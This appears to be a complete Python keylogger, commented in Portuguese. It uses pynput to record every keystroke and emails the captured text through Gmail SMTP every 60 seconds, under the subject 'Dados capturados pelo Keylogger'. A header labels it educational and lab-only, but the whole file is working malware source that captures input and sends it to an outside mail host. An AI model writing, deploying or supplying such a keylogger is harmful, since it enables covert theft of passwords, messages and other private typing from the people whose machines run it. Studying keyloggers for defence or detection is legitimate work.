# ⚠️ Uso exclusivamente educacional.
# Execute somente em laboratório próprio, com conta de teste e envio para o próprio e-mail.
# As credenciais são lidas de variáveis de ambiente (EMAIL_ORIGEM, EMAIL_DESTINO, EMAIL_SENHA).

import os
import smtplib
from email.mime.text import MIMEText
from threading import Timer

from pynput import keyboard

log = ""

EMAIL_ORIGEM = os.environ.get("EMAIL_ORIGEM")
EMAIL_DESTINO = os.environ.get("EMAIL_DESTINO")
SENHA_EMAIL = os.environ.get("EMAIL_SENHA")


def enviar_email():
    global log

    if log:
        msg = MIMEText(log, "plain", "utf-8")
        msg["Subject"] = "Dados capturados pelo Keylogger"
        msg["From"] = EMAIL_ORIGEM
        msg["To"] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587, timeout=10)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            log = ""
        except Exception as e:
            print("Erro ao enviar:", e)

    Timer(60, enviar_email).start()


def on_press(key):
    global log
    try:
        caractere = key.char
    except AttributeError:
        caractere = None

    if caractere:
        log += caractere
    elif key == keyboard.Key.space:
        log += " "
    elif key == keyboard.Key.enter:
        log += "\n"
    elif key == keyboard.Key.tab:
        log += "\t"
    elif key == keyboard.Key.backspace:
        log += " [BACKSPACE] "
    else:
        pass  # ignora shift, ctrl etc.


def main():
    if not (EMAIL_ORIGEM and EMAIL_DESTINO and SENHA_EMAIL):
        print("Defina as variáveis de ambiente EMAIL_ORIGEM, EMAIL_DESTINO e EMAIL_SENHA.")
        return

    with keyboard.Listener(on_press=on_press) as listener:
        enviar_email()
        listener.join()


if __name__ == "__main__":
    main()
